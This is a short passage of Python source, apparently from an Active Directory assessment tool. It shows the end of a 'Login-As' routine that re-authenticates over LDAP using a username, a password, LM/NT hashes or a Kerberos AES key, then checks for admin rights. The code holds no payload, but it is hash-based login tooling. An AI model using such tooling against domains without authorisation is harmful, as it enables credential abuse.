				self.domain_instances.clear()
			if hasattr(self, '_unreachable_domains') and isinstance(self._unreachable_domains, dict):
				self._unreachable_domains.clear()
			self.username = self.conn.username
			self.password = self.conn.password
			self.lmhash = self.conn.lmhash
			self.nthash = self.conn.nthash
			self.auth_aes_key = self.conn.auth_aes_key
			self.use_kerberos = self.conn.use_kerberos
			_ = self.ldap_session
			self.whoami = self.conn.who_am_i()
			if getattr(self.args, 'no_admin_check', False):
				self.is_admin = False
			else:
				self.is_admin = self._check_admin_status()
			logging.info(f"[Login-As] Successfully logged in as {self.whoami}")
			return True
		except Exception as e:
			if self.args.stack_trace:
				raise e
			logging.error(f"[Login-As] Failed to login as {domain}\\{username}: {e}")
			return False
